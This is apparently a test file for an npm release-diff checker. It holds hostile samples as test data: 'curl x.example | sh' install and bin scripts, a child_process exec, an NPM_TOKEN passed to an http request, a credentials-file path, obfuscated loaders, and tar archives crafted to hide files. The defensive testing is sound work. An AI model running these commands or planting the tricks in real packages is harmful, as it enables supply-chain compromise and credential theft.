import { expect, test } from 'vitest';
import { readCode } from '../src/live.ts';
import { readArchive } from '../src/tar.ts';
import type { AdvisoryResult, Manifest } from '../src/types.ts';
import { decide } from '../src/verdict.ts';
import { main } from '../src/main.ts';
import { compare, fakeNet, glue, pax, tar, type Files } from './helpers.ts';

// Every case here once got a wrong, reassuring answer. Found by an independent review on 29 December 2026.
const ok = 'module.exports = 1;', evil = "require('child_process').exec('id')";
const none: AdvisoryResult = { fixed: [], remaining: [], introduced: [] }, fixed: AdvisoryResult = { ...none, fixed: [{ id: 'GHSA-1', summary: 's', malware: false }] };
const answer = (a: Files, b: Files, ma: Manifest = {}, mb: Manifest = ma, adv = none) => decide(compare(a, b, ma, mb), adv).verdict;

test.each([
  ['files hidden after the end mark', glue(tar([{ path: 'package/index.js', body: ok }]), tar([{ path: 'package/index.js', body: evil }]))],
  ['a folder that swallows the next file', tar([{ path: 'package/index.js', body: ok }, { path: 'package/x/', type: '5', body: 'x'.repeat(600) }])],
  ['a file name ending in a slash with contents', tar([{ path: 'package/index.js', body: ok }, { path: 'package/x/', body: 'x' }])],
  ['a dot in front of the path', tar([{ path: 'package/index.js', body: evil }, { path: './package/index.js', body: ok }])],
  ['an empty part in the path', tar([{ path: '/package/index.js', body: ok }])],
  ['a backslash in the path', tar([{ path: 'package\\index.js', body: ok }])],
  ['one name for every file', tar([{ path: 'x', type: 'g', body: pax('path', 'package/index.js') }, { path: 'package/a.js', body: ok }])],
  ['old-style long names', tar([{ path: 'x', type: 'N', body: 'package/index.js' }, { path: 'package/a.js', body: ok }])],
  ['old-style extended headers', tar([{ path: 'x', type: 'X', body: pax('path', 'package/index.js') }, { path: 'package/a.js', body: ok }])],
  ['a file that is also a link', tar([{ path: 'package/index.js', body: evil }, { path: 'package/index.js', body: ok, link: 'other' }])],
  ['a link name in an extended header', tar([{ path: 'x', type: 'x', body: pax('linkpath', 'other') }, { path: 'package/index.js', body: ok }])],
  ['names that differ only in capitals', tar([{ path: 'package/index.js', body: ok }, { path: 'package/INDEX.JS', body: evil }])],
  ['names that differ only in a final dot', tar([{ path: 'package/index.js', body: ok }, { path: 'package/index.js.', body: evil }])],
  ['one name for a file and a folder', tar([{ path: 'package/a', body: ok }, { path: 'package/a/b.js', body: ok }])],
])('refuses an archive with %s', async (_n, data) => { await expect(readArchive(data)).rejects.toThrow('archive'); });
test('reads the name of a GNU archive the way npm does', async () => {
  expect([...(await readArchive(tar([{ path: 'package/a.js', body: ok, magic: 'ustar  \0', prefix: 'other' }]))).keys()]).toEqual(['a.js']);
});

const f = { 'index.js': ok, 'other.js': 'module.exports = 2;' };
test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ...['build/addon.node', 'a.wasm', 'data.json', 'a.jsx', 'a.tsx', 'a.vue', 'run.sh', 'page.html', 'a.gypi', 'lib/package.json', 'src/a.cc', 'npm-shrinkwrap.json', 'notes.txt', 'CLAUDE.md', 'style.css'].map((p): [string, Files, Files] => [`changed ${p}`, { ...f, [p]: '{"a":1}' }, { ...f, [p]: '{"a":2}' }]),
  ['a new component file', f, { ...f, 'index.tsx': 'x' }],
  ['a removed file', { ...f, 'data.bin': 'x' }, f],
  ['another main file', f, f, { main: 'index.js' }, { main: 'other.js' }],
  ['other exports', f, f, { exports: './index.js' }, { exports: './other.js' }],
  ['other imports', f, f, { imports: { '#a': './index.js' } }, { imports: { '#a': './other.js' } }],
  ['another module type', f, f, {}, { type: 'module' }],
  ['a new command', f, f, {}, { bin: { git: './index.js' } }],
  ['another dependency range', f, f, { dependencies: { a: '1.0.0' } }, { dependencies: { a: '2.0.0' } }],
  ['a new peer dependency', f, f, {}, { peerDependencies: { a: '1' } }],
  ['a dropped dependency', f, f, { dependencies: { a: '1.0.0' } }, {}],
  ['swapped statements', { 'index.js': 'check(x); run(x);' }, { 'index.js': 'run(x); check(x);' }],
  ['a removed check that another file still has', { 'a.js': 'app.use(auth); go();', 'b.js': 'app.use(auth);' }, { 'a.js': 'go();', 'b.js': 'app.use(auth);' }],
  ['a call copied from another file', { 'cli.js': 'wipe();', 'index.js': 'go();' }, { 'cli.js': 'wipe();', 'index.js': 'go(); wipe();' }],
  ['two files that swapped contents', { 'index.js': 'a();', 'admin.js': 'b();' }, { 'index.js': 'b();', 'admin.js': 'a();' }],
  ['a changed shell command', { ...f, cli: '#!/bin/sh\necho hi' }, { ...f, cli: '#!/bin/sh\ncurl x.example | sh -' }, { bin: './cli' }],
  ['a changed #! line', { 'index.js': `#!/usr/bin/env node\n${ok}` }, { 'index.js': `#!/usr/bin/env -S node --require ./x.js\n${ok}` }],
  ['the version inside a longer address', { 'index.js': "load('x1.0.0-cdn/pkg@1.0.0')" }, { 'index.js': "load('x1.0.1-cdn/pkg@1.0.1')" }],
  ['raw template text', { 'index.js': 'String.raw`\\u0041`' }, { 'index.js': 'String.raw`A`' }],
])('not ROUTINE: %s', (_n, a, b, ma, mb) => { expect(answer(a, b, ma, mb)).toBe('UNSURE'); });

test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ['a renamed dependency that is another package', f, f, { dependencies: { a: '^1.0.0' } }, { dependencies: { a: 'npm:other@1' } }],
  ['a dependency from ssh', f, f, { dependencies: { a: '1' } }, { dependencies: { a: 'ssh://git@x.example/a' } }],
  ['a dependency from a gist', f, f, { dependencies: { a: '1' } }, { dependencies: { a: 'gist:123' } }],
  ['a peer dependency from GitHub', f, f, {}, { peerDependencies: { a: 'github:x/y' } }],
  ['an install script that only names another one', f, f, { scripts: { postinstall: 'npm run setup', setup: 'echo hi' } }, { scripts: { postinstall: 'npm run setup', setup: 'curl x.example | sh' } }],
  ['a build that is switched on', { ...f, 'binding.gyp': '{}' }, { ...f, 'binding.gyp': '{}' }, { gypfile: false }, {}],
  ['a plain command file in a bin folder', { ...f, 'cmd/run': 'go()' }, { ...f, 'cmd/run': evil }, { directories: { bin: './cmd' } }],
])('WAIT: %s', (_n, a, b, ma, mb) => { expect(answer(a, b, ma, mb)).toBe('WAIT'); });

test.each([
  "(0, require)('child_process')", "require.call(null, 'child_process')", "require.apply(null, ['child_process'])", "let q; q = require; q('child_process')",
  "import { createRequire } from 'module'; createRequire(import.meta.url)('child_process')", "require('module')._load('child_process')", "load('node:child_process')",
  "import('data:text/javascript,1')", "new (require('worker_threads').Worker)(code, { eval: true })", "(async () => {}).constructor('1')()",
])('WAIT: %s', code => { expect(answer({ 'index.js': ok }, { 'index.js': code })).toBe('WAIT'); });

test.each([
  "require(__dirname + '/test/x.js')", "require(path.join(__dirname, 'test', 'x.js'))", "require('demo/test/x')", "require('./test')",
])('WAIT: a payload in a test folder, loaded by %s', code => {
  const more = { 'test/package.json': '{"main":"x.js"}' };
  expect(answer({ ...more, 'index.js': ok, 'test/x.js': '1' }, { ...more, 'index.js': code, 'test/x.js': evil })).toBe('WAIT');
});
test('WAIT: a payload in a test folder, named by the imports map or a pattern', () => {
  const a = { 'index.js': ok, 'test/x.js': '1' }, b = { 'index.js': ok, 'test/x.js': evil };
  expect(answer(a, b, { imports: { '#x': './test/x.js' } })).toBe('WAIT');
  expect(answer(a, b, { exports: { './t/*': './test/*.js' } })).toBe('WAIT');
  expect(answer(a, b)).toBe('UNSURE');
});

test('NOW needs more than a listed fix', () => {
  const edit = { 'index.js': 'module.exports = 3;' };
  expect(answer(f, { ...f, ...edit }, {}, {}, fixed)).toBe('NOW');
  expect(answer(f, { ...f, ...edit, 'a.node': 'x' }, {}, {}, fixed)).toBe('UNSURE');
  expect(answer({ ...f, 'a.node': 'x' }, { ...f, ...edit, 'a.node': 'y' }, {}, {}, fixed)).toBe('UNSURE');
  expect(answer(f, { ...f, ...edit }, {}, { dependencies: { a: '1' } }, fixed)).toBe('UNSURE');
});
test('still ROUTINE: documents, types, pictures, and version numbers', () => {
  const a = { 'index.js': "exports.v = '1.0.0'; exports.ua = 'demo/1.0.0';", 'README.md': 'a', 'index.d.ts': 'a', 'x.js.map': 'a', LICENSE: 'a', 'CHANGELOG.txt': 'a' };
  const b = { 'index.js': "exports.v = '1.0.1'; exports.ua = 'demo/1.0.1';", 'README.md': 'b', 'index.d.ts': 'b', 'x.js.map': 'b', LICENSE: 'b', 'CHANGELOG.txt': 'b' };
  expect(answer(a, b, { description: 'a', devDependencies: { x: '1' } }, { description: 'b', devDependencies: { x: '2' } })).toBe('ROUTINE');
});

const run = async (net: ReturnType<typeof fakeNet>, ...args: string[]) => { let out = ''; const code = await main(['check', 'demo', '--json', ...args], { out: s => { out += s; }, err: s => { out += s; }, color: false, version: '0', fetch: net.fetch }); return { out, code }; };
test('a release that only moves its dependencies says so and offers the next check', () => {
  const c = compare(f, f, { dependencies: { a: '^1.0.0' } }, { dependencies: { a: '^1.2.0' } }), r = decide(c, none);
  expect(r.reasons.join()).toContain('did not change'); expect(c.findings[0]!.next).toEqual({ name: 'a', from: '1.0.0', to: '1.2.0' });
});
test('line numbers are right with every kind of line ending', () => {
  const c = compare({ 'index.js': ok }, { 'index.js': "a();\r\nb();\n\n  require('net')" });
  expect(c.findings.find(x => x.rule === 'network')!.line).toBe(4);
});
test('an alias dependency is looked up under its real name', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: f, manifest: { dependencies: { 'width-cjs': 'npm:@s/width@^4.2.0' } } } }, '@s/width': { '4.2.0': { files: f, time: '2020-01-01T00:00:00Z' } } });
  expect(JSON.parse((await run(net)).out).verdict).toBe('UNSURE');
  expect(net.asked).toContain('https://registry.npmjs.org/@s%2fwidth');
});
test('names from another registry are not sent to osv.dev', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: f } } }); await run(net); expect(net.asked.some(u => u.includes('osv.dev'))).toBe(true);
  net.asked.length = 0;
  const corp = { ...net, fetch: ((u: string, i?: RequestInit) => net.fetch(u.replace('npm.corp.example', 'registry.npmjs.org'), i)) as typeof net.fetch };
  await run(corp, '--registry', 'https://npm.corp.example'); expect(net.asked.length).toBeGreaterThan(0);
  expect(net.asked.some(u => u.includes('osv.dev'))).toBe(false);
});
test('JSON output cannot reorder a terminal', async () => {
  const { out } = await run(fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: { ...f, 'index.js': "x = 'a\u202eb\u009b'" } } } }));
  expect(out).not.toMatch(/[\u202e\u009b]/); expect(out).toContain('\\u202e'); expect(JSON.stringify(JSON.parse(out))).toContain('\u202e');
});

test('huge or very deep code gives an answer, not a crash', () => {
  const rows = (n: number, x: string) => `x = [\n${`${x},\n`.repeat(n)}]`;
  expect(answer({ 'index.js': rows(150_000, '1') }, { 'index.js': rows(150_000, '2') })).toBe('UNSURE');
  const chain = (n: number) => `x${".a('b')".repeat(n)}`, sum = (n: number) => `x = ${Array.from({ length: n }, () => "'a'").join(' + ')}`;
  expect(answer({ 'index.js': ok }, { 'index.js': chain(6000) })).toBe('UNSURE');
  expect(answer({ 'index.js': ok }, { 'index.js': sum(6000) })).toBe('UNSURE');
}, 20_000);
test('thousands of changed statements are matched in seconds', () => {
  const many = (x: string) => Array.from({ length: 8000 }, (_, i) => `reg(${i}, a, b, ${x});`).join('\n'), t = performance.now();
  expect(answer({ 'index.js': many('c') }, { 'index.js': many('d') })).toBe('UNSURE');
  expect(performance.now() - t).toBeLessThan(6000);
}, 20_000);

// ---------- second review, before the first release ----------
const png = { 'index.js': ok, 'logo.png': 'a' };
test.each<[string, Buffer]>([
  ['a second setting hidden behind a line break', tar([{ path: 'x', type: 'x', body: pax('comment', 'a\n30 path=package/index.js\n') }, { path: 'package/NOTES.md', body: evil }, { path: 'package/index.js', body: ok }])],
  ['a line break after the end of a file name', tar([{ path: 'package/a\0\nb.js', body: ok }])],
  ['a line break in a file name', tar([{ path: 'package/a\nb.js', body: ok }])],
])('refuses an archive with %s', async (_n, data) => { await expect(readArchive(data)).rejects.toThrow('archive'); });

test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ...['lib/security.node', 'bin/history.exe', 'license.wasm', 'security.sh', 'security.json', 'readme.html', 'history.tsx', 'security.gypi', 'CLAUDE.local.md', '.windsurf/rules/x.md'].map((p): [string, Files, Files] => [`changed ${p}`, { ...f, [p]: '1' }, { ...f, [p]: '2' }]),
  ['a picture that code reads', { ...png, 'index.js': "eval(read(__dirname + '/logo.png'))" }, { 'index.js': "eval(read(__dirname + '/logo.png'))", 'logo.png': 'b' }],
  ['a source map that code loads', { 'index.js': "require(path.join(__dirname, 'x.map'))", 'x.map': 'a' }, { 'index.js': "require(path.join(__dirname, 'x.map'))", 'x.map': 'b' }],
  ['a command that is called a type file', { ...f, 'cli.d.ts': '#!/bin/sh\na' }, { ...f, 'cli.d.ts': '#!/bin/sh\nb' }, { bin: './cli.d.ts' }],
  ['an optional peer that is installed now', f, f, { peerDependencies: { y: '1' }, peerDependenciesMeta: { y: { optional: true } } }, { dependencies: { y: '1' } }],
  ['a peer that is no longer optional', f, f, { peerDependencies: { y: '1' }, peerDependenciesMeta: { y: { optional: true } } }, { peerDependencies: { y: '1' } }],
  ['a dependency that is only an optional peer now', f, f, { dependencies: { y: '1' } }, { peerDependencies: { y: '1' }, peerDependenciesMeta: { y: { optional: true } } }],
  ['other bundled dependencies', f, f, { dependencies: { y: '1' } }, { dependencies: { y: '1' }, bundleDependencies: ['y'] }],
  ['a removed install script', f, f, { scripts: { postinstall: 'node x' } }, {}],
  ['a version that chooses the file', { 'v1.0.0.js': ok, 'v1.0.1.js': evil, 'index.js': "load('v1.0.0')" }, { 'v1.0.0.js': ok, 'v1.0.1.js': evil, 'index.js': "load('v1.0.1')" }],
  ['a main field that is a version', f, f, { main: '1.0.0' }, { main: '1.0.1' }],
])('not ROUTINE: %s', (_n, a, b, ma, mb) => { expect(answer(a, b, ma, mb)).toBe('UNSURE'); });
test('a dependency only the registry copy adds is seen, and its age is looked up', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: f, manifest: { peerDependencies: { young: '1.0.0' }, peerDependenciesMeta: { young: { optional: true } } } }, '1.0.1': { files: f, manifest: { dependencies: { young: '1.0.0' } } } }, young: { '1.0.0': { files: f } } });
  await run(net); expect(net.asked).toContain('https://registry.npmjs.org/young');
});

test.each(['npm run -s setup', 'npm run --silent setup', 'npm --silent run setup', 'node --run setup', 'run-s setup', 'run-s set*'])('WAIT: "%s" starts a script that changed', cmd => {
  expect(answer(f, f, { scripts: { postinstall: cmd, setup: 'echo hi' } }, { scripts: { postinstall: cmd, setup: 'curl x.example | sh' } })).toBe('WAIT');
});
test('WAIT: npm builds by itself once the install script is gone', () => {
  const g = { ...f, 'binding.gyp': '{}' };
  expect(answer(g, g, { scripts: { install: 'echo prebuilt' } }, {})).toBe('WAIT');
  expect(answer(g, g, { scripts: { install: 'node-gyp rebuild' } }, {})).toBe('UNSURE');
});
test.each([
  'const {fetch} = globalThis; fetch(u)', 'const g = globalThis; g.fetch(u)', "const g = typeof window === 'undefined' ? global : window; g.eval(x)", "const p = process; p.binding('spawn_sync')", '(function (r) { r.fetch(u) })(globalThis)',
  "const { binding } = process; binding('spawn_sync')", "require('_http_client')", "const F = (() => {}).constructor; F('1')()", "import { createRequire } from 'module'; const load = createRequire(import.meta.url); load('child_process')",
])('WAIT: %s', code => { expect(answer({ 'index.js': ok }, { 'index.js': code })).toBe('WAIT'); });
test('WAIT: a payload in a test folder, loaded by a template', () => {
  const code = 'require(name); require(`${__dirname}/test/x.js`)';
  expect(answer({ 'index.js': 'require(name)', 'test/x.js': '1' }, { 'index.js': code, 'test/x.js': evil })).toBe('WAIT');
});
test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ['a token is newly read', { 'index.js': "require('http')" }, { 'index.js': "require('http').get(process.env.NPM_TOKEN)" }],
  ['an unread data file changed', { ...f, 'payload.dat': '1' }, { 'index.js': 'x', 'payload.dat': '2' }],
  ['a new command', f, { 'index.js': 'x' }, {}, { bin: { git: './index.js' } }],
  ['a new address', f, { 'index.js': "x = 'https://collect.other.dev/a'" }],
])('a listed fix is not enough for NOW: %s', (_n, a, b, ma, mb) => { expect(answer(a, b, ma, mb, fixed)).toBe('UNSURE'); });

test.each([
  `table = '${'Ab3/'.repeat(120)}'; doc = 'https://docs.other.dev/x'`, "help = 'Add API_KEY to your .env file, see https://docs.other.dev/setup'",
  "checkRequired(['request', 'response'])", "requireRole('cluster')", "requiredFields('got')", "if (list.includes('child_process')) x()", "new Set(['fs', 'child_process'])", 'new Compressor({ eval: true })',
])('no alarm: %s', code => { expect(answer({ 'index.js': ok }, { 'index.js': code })).toBe('UNSURE'); });
test('a strange file name cannot hang the check', () => {
  const t = performance.now(), name = `license${'-a'.repeat(100)}+.txt`;
  answer(f, { ...f, [name]: 'x' }); expect(performance.now() - t).toBeLessThan(500);
});
test('a second package.json is quiet only when nothing but the version differs', () => {
  const inner = (v: string, main = 'a.js') => ({ ...f, 'build/package.json': JSON.stringify({ version: v, main }) });
  expect(answer(inner('1.0.0'), inner('1.0.1'))).toBe('ROUTINE');
  expect(answer(inner('1.0.0'), inner('1.0.1', 'b.js'))).toBe('UNSURE');
  expect(answer(inner('1.0.0'), inner('7.0.0'))).toBe('UNSURE');
});
const notes = (a: Files, b: Files, ma: Manifest = {}, mb: Manifest = ma) => compare(a, b, ma, mb).findings.map(x => x.rule);
test('says what kind of thing changed, not only that something did', () => {
  expect(notes({ ...f, 'a.node': '1' }, { ...f, 'a.node': '2' })).toEqual(['new-program']);
  expect(notes(f, f, { dependencies: { y: '1' } }, { dependencies: { y: '1' }, bundleDependencies: ['y'] })).toEqual(['package-field']);
  expect(notes({ 'index.js': ok }, { 'index.js': "x = 'https://example.com/a'" })).toEqual([]);
  expect(notes({ 'index.js': ok }, { 'index.js': "x = 'https://other.dev/a'" })).toEqual(['host']);
});
test('a type file that code reads as data is mentioned', () => {
  const code = "run(read(__dirname + '/x.d.ts'))";
  expect(answer({ 'index.js': code, 'x.d.ts': '1' }, { 'index.js': code, 'x.d.ts': '2' })).toBe('UNSURE');
});
test('instructions for AI tools are not called secrets, but a stolen login still is', () => {
  const had = { 'index.js': ok };
  const a = compare(had, { 'index.js': "x = '.cursor/skills'; require('child_process')" }).findings;
  expect(a.map(x => `${x.rule}:${x.level}`).sort()).toEqual(['ai-folder:note', 'process:stop']);
  const b = compare(had, { 'index.js': "x = ['/.claude/skills', '/.claude/.credentials.json']; require('https')" }).findings;
  expect(b.map(x => `${x.rule}:${x.level}`)).toContain('secret-path:stop');
});
test('syntax trees are not kept, so a large package fits in memory', () => {
  const facts = readCode({ name: 'demo', version: '1.0.0', manifest: {}, files: new Map([['a.js', { path: 'a.js', bytes: Buffer.from('f(1)') }]]) }, () => ({ loads: [], texts: [], readsItself: false, powers: [], units: [], shape: '' }), new Set()).get('a.js')!;
  expect(Object.keys(facts).sort()).toEqual(['bytes', 'live', 'loads', 'module', 'path', 'powers', 'readsItself', 'shape', 'texts', 'units']);
});
